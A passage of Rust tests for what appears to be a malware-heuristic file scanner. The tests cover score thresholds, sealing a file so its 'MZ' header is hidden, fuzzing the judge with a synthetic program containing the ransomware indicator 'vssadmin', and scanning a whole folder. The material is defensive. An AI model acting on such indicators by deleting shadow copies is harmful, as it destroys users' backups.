        assert!(!weigh(2, 62).odd() && weigh(5, 65).odd() && !weigh(5, 65).bad() && weigh(30, 70).bad());
        assert!(second_opinion("{}").is_none());
        let s = seal("{\"a\":1}", b"MZ hello");
        assert!(!s.windows(2).any(|w| w == b"MZ"));
        assert_eq!(unseal(&s), Some(("{\"a\":1}".into(), b"MZ hello".to_vec())));
    }
    #[test]
    fn broken_files_are_harmless() {
        let p = program(b"vssadmin");
        for i in 0..p.len() {
            judge(&named("a.exe"), &p[..i]);
            let mut q = p.clone();
            q[i] ^= 0xff;
            judge(&named("a.exe"), &q);
        }
    }
    /// Set SS_JUDGE to a folder to list what would be asked about there.
    #[test]
    fn whole_folders() {
        let Some(root) = std::env::var_os("SS_JUDGE") else { return };
        let (mut l, mut n, mut odd, mut bytes) = (vec![std::path::PathBuf::from(root)], 0, 0, 0usize);
        let t = std::time::Instant::now();
        while let Some(p) = l.pop() {
            for e in std::fs::read_dir(p).into_iter().flatten().flatten() {
                let p = e.path();
                let name = e.file_name().to_string_lossy().into_owned();
                if e.file_type().map_or(false, |t| t.is_dir()) {
                    l.push(p)
                } else if matters(&name) {
                    let Ok(d) = std::fs::read(&p) else { continue };
                    n += 1;
                    bytes += d.len();
                    let f = judge(&named(&name), &d);
                    if f.odd() {
                        odd += 1;
                        println!("{} {:?} {}", f.score, f.why, p.display())
                    }
                }
            }
        }
        println!("{odd} of {n} files, {} MB in {:?}", bytes >> 20, t.elapsed())
    }
}
